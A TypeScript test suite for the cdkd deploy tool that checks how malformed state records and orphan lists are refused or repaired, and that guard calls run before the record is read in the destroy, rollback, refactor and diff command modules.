import { describe, expect, it } from 'vite-plus/test';
import { PASTE_PAYLOADS, spansThatRun, withPasteDir } from '../utils/paste-harness.js';
import { importSourceFiles } from '../cli/_import-source.js';
import { scrubSourcePaths } from '../cli/_scrub-source.js';
import { SHELL_ACTIVE_WHY, shellQuote } from '../../../src/utils/pasteable-command.js';
import { mkdtempSync, readFileSync, readdirSync, rmSync, writeFileSync } from 'node:fs';
import { execFileSync, spawnSync } from 'node:child_process';
import { tmpdir } from 'node:os';
import { fileURLToPath } from 'node:url';
import { dirname, join } from 'node:path';
import { stateSourceRelPaths } from '../cli/_state-source.js';
import {
  STATE_RESOURCES_MALFORMED,
  divergentRecordRegionRefusalMessage,
  hasReadableOutputs,
  hasReadableResources,
  isReadableBag,
  malformedDeployResourcesRefusalMessage,
  malformedDestroyOutputsRefusalMessage,
  malformedDestroyResourcesRefusalMessage,
  malformedExportNamesWarning,
  malformedExportSourceWarning,
  malformedLocalOutputsWarning,
  malformedLocalResourceEntriesWarning,
  malformedLocalResourcesWarning,
  malformedNestedChildOutputsRefusalMessage,
  malformedOrphanResourceAttributesRefusalMessage,
  malformedOrphanResourceEntriesRefusalMessage,
  malformedOrphanResourcePropertiesRefusalMessage,
  malformedOrphansForOrphanRefusalMessage,
  malformedOutputsRefusalMessage,
  malformedOutputsWarning,
  malformedRenderedContainersWarning,
  malformedResourceEntriesRefusalMessage,
  malformedDeployResourceEntriesRefusalMessage,
  malformedDestroyResourceEntriesRefusalMessage,
  malformedDestroyResourcePropertiesRefusalMessage,
  unaddressableUpdateRefusalMessage,
  malformedImportUnrepairedEntriesRefusalMessage,
  malformedScrubResourceEntriesRefusalMessage,
  malformedResourceEntriesWarning,
  malformedOrphanRecordsWarning,
  deployRefusesOrphanRowsReason,
  malformedOrphanRowsKeptWarning,
  malformedResourcePropertiesRefusalMessage,
  malformedResourcePropertiesWarning,
  malformedDriftResourcePropertiesRefusalMessage,
  malformedDriftResourcePropertiesWarning,
  malformedExportResourcePropertiesRefusalMessage,
  malformedExportResourcesRefusalMessage,
  malformedResourcesWarning,
  malformedStateRefusalMessage,
  refuseMalformedNestedChildOutputs,
  hasReadableOrphans,
  repairMalformedOrphanRecordsForReadOnly,
  isPreviewableOrphanRecord,
  isReadableOrphanRecord,
  unpreviewableOrphanRecords,
  unreadableOrphanRecords,
  malformedDestroyOrphansRefusalMessage,
  malformedOrphanRecordsForDestroyRefusalMessage,
  malformedOrphanRecordsRefusalMessage,
  malformedOrphansRefusalMessage,
  malformedOrphansWarning,
  refuseMalformedOrphans,
  refuseMalformedOrphanRecords,
  refuseMalformedOrphanRecordsForDestroy,
  refuseDivergentRecordRegionForDestroy,
  refuseMalformedOrphansForDestroy,
  refuseMalformedOrphansForOrphan,
  refuseMalformedOutputs,
  refuseMalformedOutputsForDestroy,
  refuseMalformedResourceEntries,
  refuseMalformedResourceEntriesForDeploy,
  refuseMalformedResourceEntriesForDestroy,
  refuseMalformedResourcePropertiesForDestroy,
  refuseMalformedResourceProperties,
  refuseMalformedResourcePropertiesForDrift,
  refuseMalformedResourcePropertiesForExport,
  refuseMalformedResourcesForExport,
  refuseMalformedResourcePropertiesForOrphan,
  refuseMalformedResourcesForDeploy,
  refuseMalformedResourcesForDestroy,
  refuseMalformedState,
  repairMalformedOrphansForReadOnly,
  repairMalformedOutputsForReadOnly,
  repairMalformedResourceEntriesForReadOnly,
  repairMalformedResourcePropertiesForReadOnly,
  repairMalformedResourcesForReadOnly,
  unreadableResourceEntries,
  unreadableResourcePropertyBags,
  type RenderedStateContainer,
  producerRecordKey,
} from '../../../src/state/malformed-resources-bag.js';
import { IDENT_MAX_CODE_POINTS, STACK_REF_MAX_CODE_POINTS, UNRENDERABLE, displayIdent, displaySafe, truncateCodePoints, cutMarker } from '../../../src/utils/display-safe.js';
import { buildProgram } from '../../../src/cli/program.js';

/**
 * Mirrors the private `safeIdentifier`, cap included, to catch a sanitized or capped name leaking
 * bare.
 */
function safeIdentifierFor(value: string): string {
  return truncateCodePoints(displaySafe(value, { asciiOnly: true }), STACK_REF_MAX_CODE_POINTS)
    .text;
}
import { isMarkedNonRetryable } from '../../../src/deployment/retryable-errors.js';
import ts from 'typescript-v6';
import { CdkdError } from '../../../src/utils/error-handler.js';
import type { StackState } from '../../../src/types/state.js';
import { isMalformedBagSourceFile, malformedBagSourceFiles } from './_malformed-resources-bag-source.js';
import { companionFiles } from '../../../scripts/provider-companion-files.ts';
import {
  DEPLOY_FLOW,
  DEPLOY_FLOW_DIR,
  readDeployFlowInRunOrder,
} from '../deployment/_deploy-flow-source.js';

const repoRoot = join(dirname(fileURLToPath(import.meta.url)), '..', '..', '..');

/**
 * Read order matters to the dominance checks; a module not listed in the order is read after the
 * listed ones.
 */
const DIFF_RECURSIVE = 'src/cli/commands/diff-recursive.ts';
const DIFF_RECURSIVE_DIR = 'src/cli/commands/diff-recursive/';
const DIFF_RECURSIVE_ORDER = [
  'logger.ts',
  'types.ts',
  'refusals.ts',
  'nested-template.ts',
  'load-state.ts',
  'printing.ts',
  'parameters-conditions.ts',
  'run-written-ssm.ts',
  'ssm-readers.ts',
  'binding-refusals.ts',
  'orphan-splice.ts',
  'masked-read-runs.ts',
  'moved-outputs.ts',
  'moved-permissions.ts',
  'outputs-failure.ts',
  'output-changes.ts',
  'untrimmed-binding.ts',
  'noecho-macs.ts',
  'noecho-notes.ts',
  'preview-record-heals.ts',
  'preview-resent-updates.ts',
  'replace-resource-preview.ts',
  'allow-change.ts',
  'naming-judges.ts',
  'masked-for-display.ts',
  'input-sources.ts',
  'undecided-inputs.ts',
  'resolve-recording.ts',
  'compute-stack-diff.ts',
  'producer-states-from.ts',
  'secret-readers.ts',
  'trust.ts',
  'child-parameters.ts',
  'passed-secret-display.ts',
  'cross-stack-taint.ts',
  'deleted-subtree-taint.ts',
  'read-once-backend.ts',
  'kept-old-copies.ts',
  'unsettled-suspects.ts',
  'preflight-refusals.ts',
  'node-refusals.ts',
  'nested-reads-preview.ts',
  'build-tree.ts',
  'stack-trees.ts',
  'previewed-stacks.ts',
  'routes.ts',
  'tree.ts',
  'json.ts',
  'render.ts',
];
function diffRecursiveModules(): string[] {
  return readdirSync(join(repoRoot, DIFF_RECURSIVE_DIR), { recursive: true, encoding: 'utf8' })
    .filter((name) => name.endsWith('.ts'))
    .map((name) => name.split('\\').join('/'));
}
function diffRecursiveFamily(): string[] {
  const rank = (name: string): number => {
    const at = DIFF_RECURSIVE_ORDER.indexOf(name);
    return at === -1 ? DIFF_RECURSIVE_ORDER.length : at;
  };
  return [
    DIFF_RECURSIVE,
    ...diffRecursiveModules()
      .sort((a, b) => rank(a) - rank(b) || a.localeCompare(b))
      .map((name) => `${DIFF_RECURSIVE_DIR}${name}`),
  ];
}

describe("the diff-recursive family's read order (go-to-k/cdkd#5835)", () => {
  it('names exactly the modules on disk, so a renamed or added module fails here by name', () => {
    expect(diffRecursiveModules().sort()).toEqual([...DIFF_RECURSIVE_ORDER].sort());
  });
});
function asFencedPath(file: string): string {
  return file.startsWith(DIFF_RECURSIVE_DIR) ? DIFF_RECURSIVE : file;
}

function nestedStackProviderFamilyCode(): string {
  const provider = 'src/provisioning/providers/nested-stack-provider.ts';
  const companions = companionFiles(join(repoRoot, provider)).map((f) =>
    f.slice(repoRoot.length + 1)
  );
  expect(companions.length, 'the nested-stack companion directory is empty').toBeGreaterThan(0);
  return [provider, ...companions].map((f) => code(f)).join('\n');
}

/**
 * Assertions read comment-stripped source: a raw grep can be satisfied by a comment quoting the
 * gate.
 */
function code(relPath: string): string {
  // The import family joins in FILE order, not execution order; guard-before-hand-off is pinned
  // separately.
  if (relPath === IMPORT_COMMAND) return importSourceFiles().map(strippedFile).join('\n');
  if (relPath === DIFF_RECURSIVE) return diffRecursiveFamily().map(strippedFile).join('\n');
  if (relPath === DEPLOY_FLOW) return readDeployFlowInRunOrder(strippedFile);
  return subjectFiles(relPath).map(strippedFile).join('\n');
}

function strippedFile(relPath: string): string {
  return readFileSync(join(repoRoot, relPath), 'utf8')
    .replace(/\/\*[\s\S]*?\*\//g, '')
    .replace(/(^|[^:])\/\/.*$/gm, '$1');
}

const SCRUB = 'src/cli/commands/scrub.ts';

/**
 * Call order, read LAST: scrub/stack.ts holds the guards, so a container read elsewhere sorts
 * above them.
 */
const SCRUB_STACK_FAMILY = [
  'src/cli/commands/scrub/stack.ts',
  'src/cli/commands/scrub/stack-resolve.ts',
  'src/cli/commands/scrub/stack-rewrite.ts',
] as const;

/** Order matters to dominance checks: the planner's guards must precede the apply and the command. */
const REFACTOR = 'src/cli/commands/refactor.ts';
const REFACTOR_DIR = 'src/cli/commands/refactor/';
const REFACTOR_ORDER = ['plan.ts', 'apply.ts', 'command.ts'] as const;
function refactorModules(): string[] {
  return readdirSync(join(repoRoot, REFACTOR_DIR), { recursive: true, encoding: 'utf8' })
    .filter((name) => name.endsWith('.ts'))
    .map((name) => name.split('\\').join('/'));
}

describe("the refactor family's read order (go-to-k/cdkd#5835)", () => {
  it('names exactly the modules on disk, so a renamed or added module fails here by name', () => {
    expect(refactorModules().sort()).toEqual([...REFACTOR_ORDER].sort());
  });
});

/**
 * Order matters to dominance checks: `replay.ts`, which holds the container and row guards, must
 * be read above the plan preview.
 */
const ROLLBACK = 'src/cli/commands/rollback.ts';
const ROLLBACK_DIR = 'src/cli/commands/rollback/';
const ROLLBACK_ORDER = [
  'render.ts',
  'options.ts',
  'guards.ts',
  'command.ts',
  'first-deploy-record.ts',
  'superseded-segments.ts',
  'ledger-hold.ts',
  'replay-context.ts',
  'replay-journal-load.ts',
  'replay.ts',
  'segment-finish.ts',
  'held-state-save.ts',
  'outcome.ts',
  'deferred-readers.ts',
  'preview.ts',
  'preview-child.ts',
  'preview-holds.ts',
  'preview-repoints.ts',
  'preview-left-live.ts',
  'preview-apply.ts',
  'preview-walk.ts',
  'preview-link-stops.ts',
  'preview-listed-rows.ts',
] as const;
function rollbackModules(): string[] {
  return readdirSync(join(repoRoot, ROLLBACK_DIR), { recursive: true, encoding: 'utf8' })
    .filter((name) => name.endsWith('.ts'))
    .map((name) => name.split('\\').join('/'));
}

describe("the rollback family's read order (go-to-k/cdkd#5835)", () => {
  it('names exactly the modules on disk, so a renamed or added module fails here by name', () => {
    expect(rollbackModules().sort()).toEqual([...ROLLBACK_ORDER].sort());
  });
});

const DESTROY_RUNNER = 'src/cli/commands/destroy-runner.ts';
const DESTROY_RUNNER_DIR = 'src/cli/commands/destroy-runner/';
const DESTROY_RUNNER_ORDER = [
  'types.ts',
  'helpers.ts',
  'preflight.ts',
  'child-records.ts',
  'emulator-custom-resources.ts',
  'run.ts',
  'under-lock.ts',
  'under-lock-steps.ts',
  'superseded-schedule.ts',
  'delete-dag.ts',
  'delete-resource.ts',
  'delete-retry.ts',
  'protection-refusal-hint.ts',
  'state-and-receiver.ts',
  'ledger-only-creates.ts',
  'unsettled-marker.ts',
] as const;
function destroyRunnerModules(): string[] {
  return readdirSync(join(repoRoot, DESTROY_RUNNER_DIR), { recursive: true, encoding: 'utf8' })
    .filter((name) => name.endsWith('.ts'))
    .map((name) => name.split('\\').join('/'));
}

describe("the destroy-runner family's read order (go-to-k/cdkd#5835)", () => {
  it('names exactly the modules on disk, so a renamed or added module fails here by name', () => {
    expect(destroyRunnerModules().sort()).toEqual([...DESTROY_RUNNER_ORDER].sort());
  });
});

/**
 * Dominance checks read run.ts alone: the family join puts preflight.ts above run.ts regardless of
 * call order.
 */
const DESTROY_RUNNER_RUN = `${DESTROY_RUNNER_DIR}run.ts`;
const DESTROY_RUNNER_PREFLIGHT = `${DESTROY_RUNNER_DIR}preflight.ts`;
const DESTROY_RUNNER_ENTRY_CALL = 'refuseMalformedRecordAndLoadJournaledOrphans(';

function strippedModule(relPath: string): string {
  const src = strippedFile(relPath);
  if (src.trim().length === 0) throw new Error(`${relPath} is empty; update DESTROY_RUNNER_ORDER`);
  return src;
}

function dominanceView(
  file: string,
  spellings: readonly string[],
  runSpellings: readonly string[] = [DESTROY_RUNNER_ENTRY_CALL]
): { src: string; spellings: readonly string[] } {
  if (file !== DESTROY_RUNNER) return { src: code(file), spellings };
  return { src: strippedModule(DESTROY_RUNNER_RUN), spellings: runSpellings };
}

describe("destroy-runner's entry refusals, pinned per module (go-to-k/cdkd#5835)", () => {
  const ENTRY_REFUSALS = [
    'refuseMalformedResourcesForDestroy(state,',
    'refuseMalformedResourceEntriesForDestroy(state,',
    'refuseMalformedResourcePropertiesForDestroy(state,',
    'refuseMalformedOrphansForDestroy(state,',
    'refuseMalformedOrphanRecordsForDestroy(state,',
  ];

  it('run.ts calls the entry helper ONCE, above its first read of the record and every later step', () => {
    const run = strippedModule(DESTROY_RUNNER_RUN);
    const callAt = run.indexOf(DESTROY_RUNNER_ENTRY_CALL);
    expect(
      callAt,
      `${DESTROY_RUNNER_RUN} no longer calls \`${DESTROY_RUNNER_ENTRY_CALL}\`, so no entry ` +
        `refusal runs before the destroy reads the record.`
    ).toBeGreaterThan(-1);
    expect(run.indexOf(DESTROY_RUNNER_ENTRY_CALL, callAt + 1), 'a second entry-helper call').toBe(-1);
    for (const read of [
      'state.resources',
      'state.orphans',
      'supersededResourcesOf(',
      'holdsSupersededResources(',
      'destroyEmptyStack(',
      'announceOrphansAndConfirm(',
      'destroyStackUnderLock(',
    ]) {
      const readAt = run.indexOf(read);
      expect(
        readAt,
        `${DESTROY_RUNNER_RUN} no longer contains \`${read}\`; this anchor is stale.`
      ).toBeGreaterThan(-1);
      expect(
        callAt,
        `${DESTROY_RUNNER_RUN} reaches \`${read}\` BEFORE it calls the entry refusals, so an ` +
          `unreadable record is counted or acted on unrefused (go-to-k/cdkd#3161, #3379, #3500).`
      ).toBeLessThan(readAt);
    }
  });

  it('the helper refuses before it reads the record or hands control back', () => {
    const preflight = strippedModule(DESTROY_RUNNER_PREFLIGHT);
    const start = preflight.indexOf(`export async function ${DESTROY_RUNNER_ENTRY_CALL}`);
    expect(start, `${DESTROY_RUNNER_PREFLIGHT} no longer defines the entry helper`).toBeGreaterThan(-1);
    const end = preflight.indexOf('\n}\n', start);
    expect(end, 'the entry helper body has no end').toBeGreaterThan(start);
    const body = preflight.slice(start, end);
    // `\b` keeps `Awaited` / `ReturnType` in the signature from matching.
    const exits = [/\bawait\b/, /\breturn\b/, /state\.orphans/, /state\.resources/].map((re) => {
      const at = body.search(re);
      expect(at, `the entry helper body no longer contains ${re}; this bound is stale`).toBeGreaterThan(-1);
      return at;
    });
    const firstExit = Math.min(...exits);
    for (const refusal of ENTRY_REFUSALS) {
      const at = body.indexOf(refusal);
      expect(
        at,
        `the entry helper no longer calls \`${refusal}\`, so the record it guards reaches ` +
          `${DESTROY_RUNNER_RUN} unrefused.`
      ).toBeGreaterThan(-1);
      expect(
        at,
        `the entry helper calls \`${refusal}\` after it awaits, returns or reads the record.`
      ).toBeLessThan(firstExit);
    }
  });
});

function subjectFiles(relPath: string): string[] {
  if (relPath === DESTROY_RUNNER) {
    const files = [
      DESTROY_RUNNER,
      ...DESTROY_RUNNER_ORDER.map((name) => `${DESTROY_RUNNER_DIR}${name}`),
    ];
    for (const file of files) {
      if (readFileSync(join(repoRoot, file), 'utf8').trim().length === 0) {
        throw new Error(`${file} is empty; update DESTROY_RUNNER_ORDER`);
      }
    }
    return files;
  }
  if (relPath === ROLLBACK) {
    const files = [ROLLBACK, ...ROLLBACK_ORDER.map((name) => `${ROLLBACK_DIR}${name}`)];
    for (const file of files) {
      if (readFileSync(join(repoRoot, file), 'utf8').trim().length === 0) {
        throw new Error(`${file} is empty; update ROLLBACK_ORDER`);
      }
    }
    return files;
  }
  if (relPath === REFACTOR) {
    const files = [REFACTOR, ...REFACTOR_ORDER.map((name) => `${REFACTOR_DIR}${name}`)];
    for (const file of files) {
      if (readFileSync(join(repoRoot, file), 'utf8').trim().length === 0) {
        throw new Error(`${file} is empty; update REFACTOR_ORDER`);
      }
    }
    return files;
  }
  if (relPath !== SCRUB) return [relPath];
  const all = scrubSourcePaths();
  for (const file of SCRUB_STACK_FAMILY) {
    if (!all.includes(file)) throw new Error(`${file} is gone; update SCRUB_STACK_FAMILY`);
  }
  const family: readonly string[] = SCRUB_STACK_FAMILY;
  return [...all.filter((file) => !family.includes(file)), ...family];
}

function subjectOf(file: string): string {
  if (file.startsWith(DESTROY_RUNNER_DIR)) return DESTROY_RUNNER;
  if (file.startsWith(REFACTOR_DIR)) return REFACTOR;
  if (file.startsWith(DEPLOY_FLOW_DIR)) return DEPLOY_FLOW;
  if (file.startsWith(ROLLBACK_DIR)) return ROLLBACK;
  return file.startsWith('src/cli/commands/scrub/') ? SCRUB : file;
}

function rawSource(relPath: string): string {
  if (relPath === DEPLOY_FLOW) return readDeployFlowInRunOrder();
  return subjectFiles(relPath)
    .map((file) => readFileSync(join(repoRoot, file), 'utf8'))
    .join('\n');
}

const IMPORT_COMMAND = 'src/cli/commands/import.ts';

function familyCode(): string {
  return malformedBagSourceFiles().map(code).join('\n');
}

function familyCodeDeclaring(decl: string): string {
  const holders = malformedBagSourceFiles()
    .map(code)
    .filter((src) => src.includes(decl));
  if (holders.length !== 1) {
    throw new Error(`${holders.length} malformed-resources-bag files declare \`${decl}\`; expected exactly 1`);
  }
  return holders[0]!;
}

function lineValue(text: string, label: string): string | undefined {
  const escaped = label.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
  return new RegExp(`^${escaped}: (.*)$`, 'm').exec(text)?.[1];
}

function expectDestroyCommandLines(
  text: string,
  expected: { inspect: string; drop?: string }
): void {
  const lines = text.split('\n');
  const commandLines = [
    `Inspect the record: ${expected.inspect}`,
    ...(expected.drop === undefined ? [] : [`Drop the record: ${expected.drop}`]),
  ];
  expect(lines.slice(1)).toEqual(commandLines);
  expect(lines[0], 'a command leaked into the prose line').not.toContain('cdkd state show');
  expect(lines[0], 'the destructive template is back in the prose').not.toContain(
    'cdkd state orphan <stack>'
  );
}

function state(resources: unknown): StackState {
  return {
    version: 10,
    stackName: 'S',
    region: 'us-east-1',
    resources: resources as StackState['resources'],
    outputs: {},
    lastModified: 0,
  };
}

const UNREADABLE: ReadonlyArray<readonly [string, unknown]> = [
  ['null', null],
  ['absent', undefined],
  ['an array', []],
  ['a number', 5],
  ['zero', 0],
  ['negative zero', -0],
  ['Infinity', Infinity],
  ['-Infinity', -Infinity],
  ['a string', 'ab'],
  ['true', true],
  ['false', false],
];

describe('repairMalformedResourcesForReadOnly', () => {
  for (const [label, value] of UNREADABLE) {
    it(`repairs ${label} and reports that it did`, () => {
      const s = state(value);
      expect(repairMalformedResourcesForReadOnly(s)).toBe(true);
      expect(s.resources).toEqual({});
    });
  }

  it('leaves a populated bag byte-identical and reports no repair', () => {
    const bag = { A: { physicalId: 'p', resourceType: 'T', properties: {} } };
    const s = state(bag);
    expect(repairMalformedResourcesForReadOnly(s)).toBe(false);
    expect(s.resources).toBe(bag);
  });

  it('leaves an EMPTY bag alone — {} is a legitimate deployed-nothing record', () => {
    const bag = {};
    const s = state(bag);
    expect(repairMalformedResourcesForReadOnly(s)).toBe(false);
    expect(s.resources).toBe(bag);
  });
});

/** `undefined` is deliberately absent: it cannot come out of `JSON.parse`. */
const UNREADABLE_ENTRY: ReadonlyArray<readonly [string, unknown]> = [
  ['null', null],
  ['an array', []],
  ['a number', 5],
  ['zero', 0],
  ['negative zero', -0],
  ['Infinity', Infinity],
  ['-Infinity', -Infinity],
  ['a string', 'ab'],
  // Falsy and both-size list values are deliberate: they expose truthiness- or length-based
  // guards.
  ['an empty string', ''],
  ['a populated list', [{ physicalId: 'p', resourceType: 'AWS::S3::Bucket', properties: {} }]],
  ['an object with no resourceType', { physicalId: 'p', properties: {} }],
  ['true', true],
  ['false', false],
];

const HEALTHY = { physicalId: 'p', resourceType: 'AWS::S3::Bucket', properties: {} };

describe('unreadableResourceEntries', () => {
  for (const [label, value] of UNREADABLE_ENTRY) {
    it(`names an entry that is ${label}, and only that entry`, () => {
      const names = unreadableResourceEntries(state({ Good: HEALTHY, Bad: value }));
      expect(names).toEqual(['Bad']);
    });
  }

  it('names EVERY unreadable entry, not the first one', () => {
    const names = unreadableResourceEntries(
      state({ A: null, Good: HEALTHY, B: 'ab', C: [], D: 5, E: true })
    );
    expect([...names].sort()).toEqual(['A', 'B', 'C', 'D', 'E']);
  });

  it('names nothing for a healthy bag, empty included', () => {
    expect(unreadableResourceEntries(state({}))).toEqual([]);
    expect(unreadableResourceEntries(state({ A: HEALTHY }))).toEqual([]);
  });

  // Must be POPULATED: inert shapes give the same output even when the guard is bypassed.
  for (const [label, value] of [
    ['a STRING', 'ab'],
    ['a POPULATED list of non-objects', ['a', 'b']],
  ] as const) {
    it(`answers [] for ${label} bag rather than inventing one id per element`, () => {
      expect(unreadableResourceEntries(state(value))).toEqual([]);
    });
  }

  for (const [label, value] of UNREADABLE) {
    it(`answers [] for a bag that is ${label}`, () => {
      expect(unreadableResourceEntries(state(value))).toEqual([]);
    });
  }

  it('keeps its bag guard, structurally — the inert shapes have no other fence', () => {
    const module = familyCodeDeclaring('export function unreadableResourceEntries(');
    const fn = module.slice(module.indexOf('export function unreadableResourceEntries'));
    const body = fn.slice(0, fn.indexOf('\n}\n'));
    // The guard must be the FIRST statement: no output assertion can see it being gated for inert
    // shapes.
    const statements = body
      .slice(body.indexOf('{') + 1)
      .split('\n')
      .map((line) => line.trim())
      .filter(Boolean);
    expect(
      statements[0],
      'the bag guard is no longer the FIRST statement of unreadableResourceEntries, so something ' +
        'can now gate it — for a boolean or numeric bag no assertion over the output would notice.'
    ).toBe('if (!hasReadableResources(state)) return [];');
    expect(body.indexOf('hasReadableResources(')).toBeLessThan(body.indexOf('Object.entries('));
  });

  it('agrees with the bag predicate on every shape it rejects', () => {
    for (const [label, value] of UNREADABLE) {
      const s = state(value);
      expect(hasReadableResources(s), `${label} is no longer an unreadable bag`).toBe(false);
      expect(unreadableResourceEntries(s), `${label} now yields entry names`).toEqual([]);
    }
  });
});

describe('refuseMalformedResourceEntries', () => {
  for (const [label, value] of UNREADABLE_ENTRY) {
    it(`refuses an entry that is ${label}, naming it, with a named code`, () => {
      let thrown: unknown;
      try {
        refuseMalformedResourceEntries(
          state({ Good: HEALTHY, BrokenRow: value }),
          'MyStack',
          'eu-west-1'
        );
      } catch (err) {
        thrown = err;
      }
      expect(thrown).toBeInstanceOf(CdkdError);
      expect((thrown as CdkdError).code).toBe(STATE_RESOURCES_MALFORMED);
      expect((thrown as CdkdError).message).toContain('BrokenRow');
      expect((thrown as CdkdError).message).toContain('MyStack');
      expect((thrown as CdkdError).message).toContain('WRITE');
      expect((thrown as CdkdError).message).toContain(
        'cdkd state show MyStack --stack-region eu-west-1 --json'
      );
      expect((thrown as CdkdError).message).not.toContain('Good');
    });
  }

  it('forwards the WHOLE list to the message, not the first entry', () => {
    const bag: Record<string, unknown> = { Good: HEALTHY };
    for (const id of ['A1', 'B2', 'C3', 'D4', 'E5', 'F6']) bag[id] = null;
    let thrown: unknown;
    try {
      refuseMalformedResourceEntries(state(bag), 'S', 'r');
    } catch (err) {
      thrown = err;
    }
    const message = (thrown as CdkdError).message;
    expect(message).toContain('6 resource record(s)');
    for (const id of ['A1', 'B2', 'C3', 'D4', 'E5']) expect(message).toContain(id);
    expect(message).toContain('and 1 more');
  });

  it('passes a healthy bag through, empty included', () => {
    expect(() => refuseMalformedResourceEntries(state({}), 'S', 'r')).not.toThrow();
    expect(() => refuseMalformedResourceEntries(state({ A: HEALTHY }), 'S', 'r')).not.toThrow();
  });

  it('stays silent on an unreadable BAG — that is the other refusal to make', () => {
    for (const [, value] of UNREADABLE) {
      expect(() => refuseMalformedResourceEntries(state(value), 'S', 'r')).not.toThrow();
    }
  });

  it('does NOT mutate the record it refuses', () => {
    const bad = null;
    const bag: Record<string, unknown> = { Good: HEALTHY, BrokenRow: bad };
    const s = state(bag);
    expect(() => refuseMalformedResourceEntries(s, 'S', 'r')).toThrow();
    expect(s.resources).toBe(bag);
    expect(Object.keys(s.resources)).toEqual(['Good', 'BrokenRow']);
    expect((s.resources as Record<string, unknown>)['BrokenRow']).toBe(bad);
    expect(s.resources['Good']).toBe(HEALTHY);
  });
});

describe('repairMalformedResourceEntriesForReadOnly', () => {
  for (const [label, value] of UNREADABLE_ENTRY) {
    it(`drops an entry that is ${label} and reports it, keeping the readable ones`, () => {
      const s = state({ Good: HEALTHY, Bad: value });
      expect(repairMalformedResourceEntriesForReadOnly(s)).toEqual(['Bad']);
      expect(s.resources['Good']).toBe(HEALTHY);
      expect(Object.keys(s.resources)).toEqual(['Good']);
    });
  }

  it('drops EVERY unreadable entry, leaving a bag the walk can finish', () => {
    const s = state({ A: null, Good: HEALTHY, B: 'ab', C: [], D: 5, E: false });
    expect([...repairMalformedResourceEntriesForReadOnly(s)].sort()).toEqual([
      'A',
      'B',
      'C',
      'D',
      'E',
    ]);
    expect(Object.keys(s.resources)).toEqual(['Good']);
    for (const entry of Object.values(s.resources)) expect(isReadableBag(entry)).toBe(true);
  });

  it('drops nothing from a healthy bag', () => {
    const bag = { A: HEALTHY };
    const s = state(bag);
    expect(repairMalformedResourceEntriesForReadOnly(s)).toEqual([]);
    expect(s.resources).toBe(bag);
  });
});

describe('the orphans CONTAINER (issue go-to-k/cdkd#3379)', () => {
  const withOrphans = (orphans: unknown): StackState =>
    ({ ...state({}), orphans }) as unknown as StackState;
  const UNREADABLE: Array<[string, unknown]> = [
    ['a string', 'abc'],
    ['a number', 5],
    ['a plain object', {}],
    ['an object carrying length', { length: 1 }],
    ['null', null],
    ['a boolean', true],
  ];

  describe('repairMalformedOrphanRecordsForReadOnly leaves a clean list alone', () => {
    const usable = {
      logicalId: 'Keep',
      orphanedAt: 1,
      state: { physicalId: 'p', resourceType: 'AWS::SQS::Queue', properties: {} },
    };

    it('does not MATERIALIZE an absent field, and returns nothing', () => {
      const state = withOrphans(undefined);
      expect(repairMalformedOrphanRecordsForReadOnly(state)).toEqual([]);
      expect(state.orphans, 'an absent container was materialized').toBeUndefined();
    });

    it('keeps the SAME array when every row is usable', () => {
      const rows = [usable];
      const state = withOrphans(rows);
      expect(repairMalformedOrphanRecordsForReadOnly(state)).toEqual([]);
      expect(state.orphans, 'a clean list was rebuilt').toBe(rows);
    });

    it('drops only the unusable rows, and names them', () => {
      const rows = [usable, 5, { logicalId: 'Gone', orphanedAt: 1 }];
      const state = withOrphans(rows);
      expect(repairMalformedOrphanRecordsForReadOnly(state)).toEqual(['', 'Gone']);
      expect(state.orphans).toEqual([usable]);
    });
  });

  describe('the ROW predicates (go-to-k/cdkd#3500)', () => {
    const usable = {
      logicalId: 'Keep',
      orphanedAt: 1,
      state: { physicalId: 'p', resourceType: 'AWS::SQS::Queue', properties: {} },
    };

    it('BOTH refuse a row with no string `physicalId` — the one field a row alone owes', () => {
      for (const physicalId of [undefined, 5, {}, null] as const) {
        const row = {
          ...usable,
          state: { ...usable.state, physicalId: physicalId as unknown as string },
        };
        const label = JSON.stringify(physicalId ?? null);
        expect(isReadableOrphanRecord(row), `readable: ${label}`).toBe(false);
        expect(isPreviewableOrphanRecord(row), `previewable: ${label}`).toBe(false);
      }
      const empty = { ...usable, state: { ...usable.state, physicalId: '' } };
      expect(isReadableOrphanRecord(empty), 'an empty physicalId is not a handle').toBe(false);
      expect(isPreviewableOrphanRecord(empty)).toBe(false);
    });

    it('agree on every shape EXCEPT a torn `properties` / `attributes` map', () => {
      const tornProperties = {
        ...usable,
        state: { ...usable.state, properties: 'abcdef' as unknown as Record<string, unknown> },
      };
      expect(isPreviewableOrphanRecord(tornProperties)).toBe(true);
      expect(isReadableOrphanRecord(tornProperties)).toBe(false);
      const tornAttributes = {
        ...usable,
        state: { ...usable.state, attributes: 5 as unknown as Record<string, unknown> },
      };
      expect(isPreviewableOrphanRecord(tornAttributes)).toBe(true);
      expect(isReadableOrphanRecord(tornAttributes)).toBe(false);
      for (const shape of [null, 5, 'abc', {}, { logicalId: 5, orphanedAt: 1, state: usable.state }]) {
        expect(isPreviewableOrphanRecord(shape), `previewable: ${JSON.stringify(shape)}`).toBe(
          false
        );
        expect(isReadableOrphanRecord(shape), `readable: ${JSON.stringify(shape)}`).toBe(false);
      }
      expect(isPreviewableOrphanRecord(usable)).toBe(true);
      expect(isReadableOrphanRecord(usable)).toBe(true);
    });

    it('both name a state that is not a list as NOTHING, which is the container guard\'s job', () => {
      for (const container of ['abc', 5, {}, null, undefined]) {
        expect(
          unreadableOrphanRecords(withOrphans(container)),
          `unreadable: ${String(container)}`
        ).toEqual([]);
        expect(
          unpreviewableOrphanRecords(withOrphans(container)),
          `unpreviewable: ${String(container)}`
        ).toEqual([]);
      }
    });

    it('name the rows they reject: `null` (diff) or the `\'\'` stand-in (warnings) for an unusable id', () => {
      const rows = [usable, { logicalId: 'Named', orphanedAt: 1 }, 5, { logicalId: '', orphanedAt: 1 }];
      expect(unpreviewableOrphanRecords(withOrphans(rows))).toEqual(['Named', null, '']);
      expect(unreadableOrphanRecords(withOrphans(rows))).toEqual(['Named', '', '']);
    });
  });

  describe('hasReadableOrphans', () => {
    it.each(UNREADABLE)('rejects %s', (_label, value) => {
      expect(hasReadableOrphans(withOrphans(value))).toBe(false);
    });

    it('accepts a list, empty or not', () => {
      expect(hasReadableOrphans(withOrphans([]))).toBe(true);
      expect(hasReadableOrphans(withOrphans([{ logicalId: 'A' }]))).toBe(true);
    });

    it('accepts an ABSENT container, which is the ordinary record', () => {
      expect(hasReadableOrphans(state({}))).toBe(true);
      expect(hasReadableOrphans(withOrphans(undefined))).toBe(true);
    });

    it('says nothing about the ENTRIES, which are unreadableOrphanRecords question', () => {
      expect(hasReadableOrphans(withOrphans([null, 'x', 5]))).toBe(true);
    });
